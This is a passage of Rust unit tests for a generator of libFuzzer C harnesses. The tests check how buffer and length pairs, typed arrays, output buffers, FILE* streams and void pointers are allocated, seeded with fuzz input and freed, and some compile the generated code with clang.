        // array pointer and the count INDEPENDENTLY handed the callee a 1-element
        // fabricated array with a huge fuzzed count, so it indexed far out of
        // bounds — a spurious heap/stack-buffer-overflow that was the ONLY
        // "finding" of hands-off libde265/cgltf runs. The pair must allocate
        // `count` elements so array and length agree. (`int *` element so the
        // registry resolves it to a non-byte scalar without a struct def.)
        let (_out_guard, out) = temp_dir("emit-typed-array");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C777".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/tok.c"),
            target: cfunction("tokenize"),
            params: vec![
                CParameter {
                    name: "tokens".to_owned(),
                    c_type: "int *".to_owned(),
                },
                CParameter {
                    name: "num_tokens".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/tok.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("calloc(") && main.contains("sizeof(*tokens)"),
            "array must be calloc'd to the count, got:\n{main}",
        );
        assert!(
            main.contains("(size_t)(tokens ? _bhf_n_tokens : 0)"),
            "num_tokens must mirror the array length, not be independently fuzzed, got:\n{main}",
        );
        assert!(
            main.contains("free((void *)tokens)"),
            "the allocated array must be freed, got:\n{main}",
        );
    }

    #[test]
    fn reverse_count_typed_array_pair_preserves_order_and_shared_extent() {
        let defs =
            c_parser::parse_c_type_defs("typedef struct { int start; int end; } regmatch_t;")
                .unwrap();
        let registry = TypeRegistry::from_defs([&defs]);
        let params = vec![
            CParameter {
                name: "nmatch".to_owned(),
                c_type: "size_t".to_owned(),
            },
            CParameter {
                name: "pmatch".to_owned(),
                c_type: "regmatch_t *".to_owned(),
            },
        ];
        let emissions = build_param_decoders(
            &params,
            &registry,
            &[],
            None,
            false,
            false,
            DecoderLimits::default(),
            "regexec",
            false,
        )
        .expect("reverse typed-array pair");
        assert_eq!(emissions[0].arg, "nmatch");
        assert_eq!(emissions[1].arg, "pmatch");
        assert!(emissions[0].decl.contains("_bhf_n_pmatch"));
        assert!(emissions[0].decl.contains("calloc"));
        assert!(emissions[0].decl.contains("nmatch ="));
        assert_eq!(emissions[1].free.as_deref(), Some("free((void *)pmatch)"));
    }

    /// Each element of a typed array is decoded in a loop over its count, a
    /// pointer field's pointee in storage of one slot per element allocated
    /// before the loop, and what the elements own is freed before the array.
    #[test]
    fn typed_array_elements_decode_in_a_loop_over_the_count() {
        let decode = |defs: &str, c_type: &str| {
            let defs = c_parser::parse_c_type_defs(defs).unwrap();
            let registry = TypeRegistry::from_defs([&defs]);
            let params = [("items", c_type), ("count", "size_t")]
                .iter()
                .map(|(name, c_type)| CParameter {
                    name: (*name).to_owned(),
                    c_type: (*c_type).to_owned(),
                })
                .collect::<Vec<_>>();
            build_param_decoders(
                &params,
                &registry,
                &[],
                None,
                false,
                false,
                DecoderLimits::default(),
                "check",
                false,
            )
            .expect("typed-array pair")
        };
        let emissions = decode(
            "typedef struct { int a; const char *label; int *weight; } item_t;",
            "const item_t *",
        );
        let decl = &emissions[0].decl;
        for part in [
            "item_t *_bhf_elems_items = (item_t *)items",
            "int *_bhf_pf__bhf_elems_items__bhf_e_items__weight = (int *)calloc(_bhf_n_items ? _bhf_n_items : 1, sizeof(int))",
            "for (_bhf_e_items = 0; _bhf_elems_items && _bhf_pf__bhf_elems_items__bhf_e_items__weight && _bhf_e_items < _bhf_n_items; ++_bhf_e_items) {",
            "_bhf_elems_items[_bhf_e_items].a = bhf_i32(&Cur)",
            "_bhf_elems_items[_bhf_e_items].label = bhf_c_string(&Cur, 256)",
            "_bhf_elems_items[_bhf_e_items].weight = &_bhf_pf__bhf_elems_items__bhf_e_items__weight[_bhf_e_items]",
        ] {
            assert!(decl.contains(part), "{part}\n{decl}");
        }
        let free = emissions[0].free.as_deref().unwrap();
        assert!(
            free.ends_with(
                "free((void *)_bhf_elems_items[_bhf_e_items].label); }; \
                 free((void *)_bhf_pf__bhf_elems_items__bhf_e_items__weight); \
                 free((void *)items)"
            ),
            "{free}"
        );
        assert_eq!(
            emissions[1].decl,
            "size_t count = (size_t)(items ? _bhf_n_items : 0)"
        );

        // A scalar element is decoded too.
        let scalars = decode("typedef struct { int a; } item_t;", "int *");
        assert!(
            scalars[0]
                .decl
                .contains("_bhf_elems_items[_bhf_e_items] = bhf_i32(&Cur)"),
            "{}",
            scalars[0].decl
        );
        let plain = decode("typedef struct { int a; } item_t;", "item_t *");
        assert_eq!(plain[0].free.as_deref(), Some("free((void *)items)"));
    }

    #[test]
    fn in_memory_parser_uses_null_for_optional_url_and_encoding_metadata() {
        let params = vec![
            CParameter {
                name: "buffer".to_owned(),
                c_type: "const char *".to_owned(),
            },
            CParameter {
                name: "size".to_owned(),
                c_type: "int".to_owned(),
            },
            CParameter {
                name: "URL".to_owned(),
                c_type: "const char *".to_owned(),
            },
            CParameter {
                name: "encoding".to_owned(),
                c_type: "const char *".to_owned(),
            },
            CParameter {
                name: "options".to_owned(),
                c_type: "int".to_owned(),
            },
        ];
        let emissions = build_param_decoders(
            &params,
            &TypeRegistry::default(),
            &[],
            None,
            false,
            false,
            DecoderLimits::default(),
            "xmlReadMemory",
            false,
        )
        .expect("xmlReadMemory-shaped parser params");
        assert!(emissions[0].decl.contains("Data"));
        assert!(emissions[1].decl.contains("Size"));
        assert_eq!(emissions[2].decl, "const char * URL = NULL");
        assert_eq!(emissions[3].decl, "const char * encoding = NULL");
        assert_eq!(emissions[4].decl, "int options = 0");

        // Without a preceding memory buffer/length pair, the same names may be
        // required inputs and must remain ordinary decoded strings.
        let standalone = build_param_decoders(
            &params[2..4],
            &TypeRegistry::default(),
            &[],
            None,
            false,
            false,
            DecoderLimits::default(),
            "setEncoding",
            false,
        )
        .expect("standalone metadata params");
        assert!(standalone[0].decl.contains("bhf_c_string"));
        assert!(standalone[1].decl.contains("bhf_c_string"));
    }

    #[test]
    fn webp_interleaved_decode_derives_bounded_output_geometry() {
        let params = vec![
            CParameter {
                name: "data".to_owned(),
                c_type: "const uint8_t *".to_owned(),
            },
            CParameter {
                name: "data_size".to_owned(),
                c_type: "size_t".to_owned(),
            },
            CParameter {
                name: "output".to_owned(),
                c_type: "uint8_t *".to_owned(),
            },
            CParameter {
                name: "output_size".to_owned(),
                c_type: "size_t".to_owned(),
            },
            CParameter {
                name: "output_stride".to_owned(),
                c_type: "int".to_owned(),
            },
        ];
        let registry = TypeRegistry::default();
        let mut emissions = build_param_decoders(
            &params,
            &registry,
            &[],
            None,
            false,
            false,
            DecoderLimits::default(),
            "WebPDecodeRGBAInto",
            false,
        )
        .expect("WebP decode-into params");

        bind_webp_interleaved_output_geometry(
            "WebPDecodeRGBAInto",
            &params,
            &registry,
            &mut emissions,
        );
        assert!(emissions[2]
            .decl
            .contains("WebPGetInfo(data, data_size, &_bhf_image_width, &_bhf_image_height)"));
        assert!(emissions[2]
            .decl
            .contains("_bhf_image_stride = (size_t)_bhf_image_width * 4u"));
        assert!(emissions[2].decl.contains("(16u << 20)"));
        assert!(emissions[2].decl.contains("_bhf_generic_capacity"));
        assert!(emissions[3].decl.contains("_bhf_output_capacity"));
        assert!(emissions[4].decl.contains("_bhf_image_geometry_valid ?"));
        assert!(emissions[4].decl.contains("bhf_i32(&Cur)"));

        let mut planar = build_param_decoders(
            &params,
            &registry,
            &[],
            None,
            false,
            false,
            DecoderLimits::default(),
            "WebPDecodeYUVInto",
            false,
        )
        .expect("stand-in planar params");
        bind_webp_interleaved_output_geometry("WebPDecodeYUVInto", &params, &registry, &mut planar);
        assert!(!planar[2].decl.contains("WebPGetInfo"));
        assert!(planar[4].decl.contains("bhf_i32"));
    }

    #[test]
    fn typed_pointer_with_non_count_neighbor_is_not_mis_paired_as_array() {
        // `(int *out, int flags)` — the second int is a bitmap, not a count, so the
        // typed-array pairing must NOT fire (no `_bhf_n_out`); the params fall to the
        // standalone decoders.
        let (_out_guard, out) = temp_dir("emit-no-mispair");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C778".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/x.c"),
            target: cfunction("configure"),
            params: vec![
                CParameter {
                    name: "out".to_owned(),
                    c_type: "int *".to_owned(),
                },
                CParameter {
                    name: "flags".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/x.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            !main.contains("_bhf_n_out"),
            "a non-count int neighbor must not trigger array pairing, got:\n{main}",
        );
    }

    #[test]
    fn non_const_output_buffer_pair_allocates_instead_of_aliasing_const_data() {
        // cwalk shape: `cwk_path_join(.., char *buffer, size_t buffer_size)`.
        // The non-const buffer must NOT alias libFuzzer's const `Data` — writing
        // to it aborts the run ("fuzz target overwrites its const input"). It
        // gets a writable, fuzz-seeded allocation that is freed.
        let (_out_guard, out) = temp_dir("emit-out-buf");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C00B".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/path.c"),
            target: cfunction("join"),
            params: vec![
                CParameter {
                    name: "buffer".to_owned(),
                    c_type: "char *".to_owned(),
                },
                CParameter {
                    name: "buffer_size".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "size_t".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/path.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();

        assert!(
            !main.contains("char * buffer = (char *)Data"),
            "non-const output buffer must not alias const Data:\n{main}",
        );
        assert!(
            main.contains("buffer = (char *)malloc"),
            "non-const output buffer should be heap-allocated:\n{main}",
        );
        assert!(
            main.contains("memcpy(buffer, Data, _bhf_cap_buffer)"),
            "allocated buffer should be seeded with the fuzz bytes:\n{main}",
        );
        assert!(
            main.contains("buffer_size = (size_t)(buffer ? _bhf_cap_buffer : 0)"),
            "the advertised length must be zero on allocation failure:\n{main}",
        );
        assert!(
            main.contains("free(buffer)"),
            "allocated buffer must be freed:\n{main}",
        );
    }

    #[test]
    fn buffer_with_non_length_neighbor_falls_back_to_individual_decoders() {
        let (_out_guard, out) = temp_dir("emit-no-pair");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C005".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/x.c"),
            target: cfunction("send"),
            params: vec![
                CParameter {
                    name: "msg".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "flags".to_owned(),
                    c_type: "uint32_t".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("bhf_c_string(&Cur, 4096)"),
            "no length neighbor: buffer should use bhf_c_string",
        );
        assert!(
            main.contains("free(msg)"),
            "non-paired heap buffer still needs free()",
        );
    }

    #[test]
    fn zlib_style_output_and_input_buffers_are_supported() {
        let (_out_guard, out) = temp_dir("emit-zlib-compress");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C006".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/compress.c"),
            target: cfunction("compress"),
            params: vec![
                CParameter {
                    name: "dest".to_owned(),
                    c_type: "Bytef *".to_owned(),
                },
                CParameter {
                    name: "destLen".to_owned(),
                    c_type: "uLongf *".to_owned(),
                },
                CParameter {
                    name: "source".to_owned(),
                    c_type: "const Bytef *".to_owned(),
                },
                CParameter {
                    name: "sourceLen".to_owned(),
                    c_type: "uLong".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["zlib.h".to_owned()],
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/compress.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();

        assert!(
            main.contains("Bytef * dest = (Bytef *)malloc"),
            "output byte buffer should be heap-allocated, got:\n{main}",
        );
        assert!(
            main.contains("uLongf _bhf_out_destLen = (uLongf)(dest ? _bhf_cap_dest : 0)"),
            "output length pointer should be initialized to buffer capacity, got:\n{main}",
        );
        assert!(
            main.contains("uLongf *destLen = &_bhf_out_destLen"),
            "output length pointer should point at harness-owned storage, got:\n{main}",
        );
        assert!(
            main.contains("const Bytef * source = (const Bytef *)Data"),
            "input byte buffer should borrow libFuzzer Data, got:\n{main}",
        );
        assert!(
            main.contains("uLong sourceLen = (uLong)Size"),
            "input length should mirror libFuzzer Size, got:\n{main}",
        );
        assert!(
            main.contains("int R = compress(dest, destLen, source, sourceLen);"),
            "target call should pass the synthesized arguments, got:\n{main}",
        );
        assert!(
            main.contains("free(dest)"),
            "heap-allocated output buffer should be released, got:\n{main}",
        );
    }

    #[test]
    fn reverse_size_buffer_pairs_match_brotli_one_shot_contract() {
        let (_out_guard, out) = temp_dir("emit-brotli-decompress");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C-BROTLI".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/decode.c"),
            target: cfunction("BrotliDecoderDecompress"),
            params: vec![
                CParameter {
                    name: "encoded_size".to_owned(),
                    c_type: "size_t".to_owned(),
                },
                CParameter {
                    name: "encoded_buffer".to_owned(),
                    c_type: "const uint8_t *".to_owned(),
                },
                CParameter {
                    name: "decoded_size".to_owned(),
                    c_type: "size_t *".to_owned(),
                },
                CParameter {
                    name: "decoded_buffer".to_owned(),
                    c_type: "uint8_t *".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["brotli/decode.h".to_owned()],
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/decode.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("size_t encoded_size = (size_t)Size"),
            "reverse input length must cover the whole Data span:\n{main}"
        );
        assert!(
            main.contains("const uint8_t * encoded_buffer = (const uint8_t *)Data"),
            "reverse input pointer must borrow Data:\n{main}"
        );
        assert!(
            main.contains("size_t _bhf_cap_decoded_buffer = 1024 * 1024"),
            "one-shot decompression needs a bounded expansion budget:\n{main}"
        );
        assert!(
            main.contains(
                "size_t _bhf_out_decoded_size = (size_t)(decoded_buffer ? _bhf_cap_decoded_buffer : 0)"
            ),
            "reverse output length must advertise the allocated capacity:\n{main}"
        );
        assert!(
            main.contains("BrotliDecoderDecompress(encoded_size, encoded_buffer, decoded_size, decoded_buffer)"),
            "argument order must remain the public API order:\n{main}"
        );
        assert!(main.contains("free(decoded_buffer)"), "{main}");
    }

    #[test]
    fn scalar_output_capacity_does_not_consume_input_buffer_pair() {
        let (_out_guard, out) = temp_dir("emit-output-capacity-and-input-pair");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CVOID-CAP".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/compress_mem.c"),
            target: cfunction("compress_mem_to_mem"),
            params: vec![
                CParameter {
                    name: "pOut_buf".to_owned(),
                    c_type: "void *".to_owned(),
                },
                CParameter {
                    name: "out_buf_len".to_owned(),
                    c_type: "size_t".to_owned(),
                },
                CParameter {
                    name: "pSrc_buf".to_owned(),
                    c_type: "const void *".to_owned(),
                },
                CParameter {
                    name: "src_buf_len".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "size_t".to_owned(),
            target_includes: vec!["compress_mem.h".to_owned()],
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/compress_mem.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();

        assert!(
            main.contains("void * pOut_buf = (void *)malloc"),
            "mutable output buffer with scalar capacity should be heap-allocated, got:\n{main}",
        );
        assert!(
            main.contains("size_t out_buf_len = (size_t)(pOut_buf ? _bhf_cap_pOut_buf : 0)"),
            "output scalar capacity should mirror the heap buffer capacity, got:\n{main}",
        );
        assert!(
            main.contains("const void * pSrc_buf = (const void *)Data"),
            "input buffer should borrow libFuzzer Data, got:\n{main}",
        );
        assert!(
            main.contains("size_t src_buf_len = (size_t)Size"),
            "input length should mirror libFuzzer Size after output capacity pair, got:\n{main}",
        );
        assert!(
            !main.contains("size_t src_buf_len = bhf_bounded_length"),
            "input length must not be decoded independently of Data, got:\n{main}",
        );
        assert!(
            main.contains("free(pOut_buf)"),
            "heap-allocated output buffer should be released, got:\n{main}",
        );
    }

    #[test]
    fn unnamed_read_buffer_capacity_stays_coupled_to_its_allocation() {
        let buffer = CParameter {
            name: "arg1".to_owned(),
            c_type: "void *".to_owned(),
        };
        let length = CParameter {
            name: "arg2".to_owned(),
            c_type: "size_t".to_owned(),
        };

        assert!(looks_like_output_capacity_pair(
            &buffer,
            &length,
            "archive_read_data"
        ));
        assert!(
            !looks_like_output_capacity_pair(&buffer, &length, "archive_write_data"),
            "an unnamed writable pointer on a write API is input, not output"
        );

        let (buffer_emission, length_emission) =
            pair_output_buffer_capacity(&buffer, &length, "archive_read_data");
        assert!(buffer_emission.decl.contains("size_t _bhf_cap_arg1"));
        assert!(buffer_emission.decl.contains("malloc(_bhf_cap_arg1"));
        assert_eq!(
            length_emission.decl,
            "size_t arg2 = (size_t)(arg1 ? _bhf_cap_arg1 : 0)"
        );
    }

    #[test]
    fn buffer_length_pair_uses_registry_for_const_byte_typedefs() {
        let (_work_guard, work) = temp_dir("emit-byte-typedef-pair");
        let header_source = r#"
            #include <stddef.h>
            typedef unsigned char mz_uint8;
            unsigned long checksum(unsigned long crc, const mz_uint8 *ptr, size_t buf_len);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let out = work.join("harness");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CBYTE-TYPEDEF".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/checksum.c"),
            target: cfunction("checksum"),
            params: vec![
                CParameter {
                    name: "crc".to_owned(),
                    c_type: "unsigned long".to_owned(),
                },
                CParameter {
                    name: "ptr".to_owned(),
                    c_type: "const mz_uint8 *".to_owned(),
                },
                CParameter {
                    name: "buf_len".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "unsigned long".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: vec![PathBuf::from("/tmp/checksum.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();

        // The pair borrows the input `crc` did not read, and its length is
        // the size of that span.
        assert!(
            main.contains("const mz_uint8 * ptr = (const mz_uint8 *)_bhf_rest_p"),
            "const byte typedef pointer should borrow libFuzzer Data, got:\n{main}",
        );
        assert!(
            main.contains("size_t buf_len = (size_t)_bhf_rest_size_p"),
            "typedef byte pointer length should mirror libFuzzer Size, got:\n{main}",
        );
        assert!(
            main.contains("unsigned long R = checksum(crc, ptr, buf_len);"),
            "target call should pass the borrowed pointer/length pair, got:\n{main}",
        );
        assert!(
            !main.contains("_bhf_out_ptr"),
            "const input byte pointer must not be decoded as a scalar output pointer:\n{main}",
        );
    }

    #[test]
    fn generate_c_direct_harness_drives_file_pointer_with_fmemopen() {
        let (_work_guard, work) = temp_dir("emit-file-pointer");
        let header = work.join("target.h");
        let header_source = r#"
            #include <stdio.h>
            int parse_stream(FILE *stream);
        "#;
        fs::write(&header, header_source).unwrap();
        fs::write(
            work.join("jdmaster.h"),
            "struct jpeg_decomp_master; struct hostile_private { struct jpeg_decomp_master pub; };\n",
        )
        .unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CFILE".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("parse_stream"),
            params: vec![CParameter {
                name: "stream".to_owned(),
                c_type: "FILE *".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("#define _GNU_SOURCE"));
        assert!(main.contains("#include <stdio.h>"));
        assert!(main.contains("bhf_fmemopen(_bhf_file_buf_stream, Size)"));
        assert!(main.contains("if (stream) fclose(stream); free(_bhf_file_buf_stream);"));
        assert!(main.contains("int R = parse_stream(stream);"));

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping generated C FILE* harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("file_main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstdout:\n{}\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    /// The stream a FILE* parameter gets reads back exactly the input bytes,
    /// and an empty input gives an empty stream, on every host (Windows has
    /// no fmemopen).
    #[test]
    fn bhf_fmemopen_reads_back_the_input_bytes() {
        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping stream round trip: clang not on PATH");
            return;
        }
        let (_work_guard, work) = temp_dir("fmemopen-round-trip");
        let source = work.join("stream.c");
        fs::write(
            &source,
            r#"#define _GNU_SOURCE
#include <stdio.h>
#include "bhf_decode.h"
int main(void) {
    unsigned char input[4] = {'W', 'G', 'T', '1'};
    unsigned char back[8] = {0};
    FILE *stream = bhf_fmemopen(input, sizeof input);
    if (!stream) return 2;
    if (fread(back, 1, sizeof back, stream) != 4 || memcmp(back, input, 4) != 0) return 3;
    fclose(stream);
    stream = bhf_fmemopen(input, 0);
    if (!stream || fgetc(stream) != EOF) return 4;
    fclose(stream);
    return 0;
}
"#,
        )
        .unwrap();
        let program = work.join(if cfg!(windows) {
            "stream.exe"
        } else {
            "stream"
        });
        let output = Command::new("clang")
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg(&source)
            .arg("-o")
            .arg(&program)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );
        let status = Command::new(&program).status().expect("run stream probe");
        assert!(status.success(), "stream probe exited {status}");
    }

    #[test]
    fn generate_c_direct_harness_drives_miniz_file_macro_pointer() {
        let (_work_guard, work) = temp_dir("emit-mz-file-pointer");
        let header = work.join("target.h");
        let header_source = r#"
            #include <stdio.h>
            #define MZ_FILE FILE
            int parse_cfile(MZ_FILE *stream);
        "#;
        fs::write(&header, header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CMZFILE".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("parse_cfile"),
            params: vec![CParameter {
                name: "stream".to_owned(),
                c_type: "MZ_FILE *".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("#include <stdio.h>"));
        assert!(main.contains("#include \"target.h\""));
        assert!(
            main.contains("MZ_FILE * stream = (MZ_FILE *)(_bhf_file_buf_stream ? bhf_fmemopen(")
        );
        assert!(main.contains("int R = parse_cfile(stream);"));
        assert!(main.contains("if (stream) fclose(stream); free(_bhf_file_buf_stream);"));

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping generated C MZ_FILE* harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("mz_file_main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstdout:\n{}\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn generate_c_direct_harness_drives_standalone_void_pointer() {
        let (_work_guard, work) = temp_dir("emit-void-pointer");
        let header = work.join("target.h");
        let header_source = r#"
            int parse_opaque(void *opaque);
        "#;
        fs::write(&header, header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CVOID".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("parse_opaque"),
            params: vec![CParameter {
                name: "opaque".to_owned(),
                c_type: "void *".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("void * opaque = calloc(Size ? Size : 1, 1)"));
        assert!(main.contains("if (opaque && Size) memcpy(opaque, Data, Size)"));
        assert!(main.contains("int R = parse_opaque(opaque);"));
        assert!(main.contains("free(opaque);"));

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping generated C void* harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("void_main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstdout:\n{}\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn strip_redundant_callback_typedef_drops_leading_typedef_keeps_trampoline() {
        let param = CParamEmission {
            support: Some(
                "typedef int (*cb_t)(void *, int);\n\
